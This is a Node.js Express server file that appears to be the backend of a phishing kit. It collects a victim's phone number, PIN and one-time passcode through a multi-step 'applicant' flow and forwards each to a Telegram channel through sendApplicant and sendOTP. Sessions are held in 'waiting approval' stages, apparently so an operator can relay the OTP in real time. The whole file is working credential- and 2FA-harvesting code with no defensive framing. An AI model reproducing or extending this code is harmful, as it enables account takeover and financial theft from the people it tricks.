// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const { sendApplicant, sendOTP } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const PORT = process.env.PORT || 10000;

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// 1. Start session
app.post('/api/start', (req, res) => {
  try {
    const session = db.createSession();
    res.json({ sessionId: session.id });
  } catch (e) {
    console.error('start error:', e);
    res.status(500).json({ error: e.message });
  }
});

// 2. Submit phone + PIN
app.post('/api/submit-applicant', async (req, res) => {
  try {
    const { sessionId, phone, pin } = req.body;
    const session = db.getSession(sessionId);
    if (!session) return res.status(400).json({ error: 'Invalid session' });

    db.updateSession(sessionId, { phone, pin, stage: 'WAITING_APPROVAL' });
    await sendApplicant(sessionId, phone, pin);
    res.json({ success: true });
  } catch (e) {
    console.error('submit-applicant error:', e);
    res.status(500).json({ error: e.message });
  }
});

// 3. Submit OTP
app.post('/api/submit-otp', async (req, res) => {
  try {
    const { sessionId, otp } = req.body;
    const session = db.getSession(sessionId);
    if (!session) return res.status(400).json({ error: 'Invalid session' });

    db.updateSession(sessionId, {
      otp,
      otpStatus: 'SUBMITTED',
      stage: 'WAITING_OTP_APPROVAL'
    });
    await sendOTP(sessionId, session.phone, otp);
    res.json({ success: true });
  } catch (e) {
    console.error('submit-otp error:', e);
    res.status(500).json({ error: e.message });
  }
});

// 4. Status polling
app.get('/api/status/:sessionId', (req, res) => {
  const session = db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  res.json({
    stage: session.stage,
    otpStatus: session.otpStatus
  });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running at http://localhost:${PORT}`);
});